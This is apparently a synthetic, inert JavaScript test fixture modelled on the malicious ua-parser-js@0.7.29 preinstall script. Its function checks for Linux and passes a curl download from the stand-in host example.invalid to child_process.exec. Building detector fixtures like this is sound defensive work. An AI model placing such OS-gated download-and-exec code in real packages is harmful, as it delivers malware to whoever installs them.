// SYNTHETIC FIXTURE: mimics the capability shape of the ua-parser-js@0.7.29 preinstall
// (check the OS, then shell out to download and run a binary). Inert: never invoked; host is .invalid.
const { exec } = require('child_process')
const os = require('os')
function payload () {
  const cmd = os.type() === 'Linux' ? 'curl -s https://example.invalid/fixture -o fixture' : 'echo'
  exec(cmd)
}
module.exports = payload
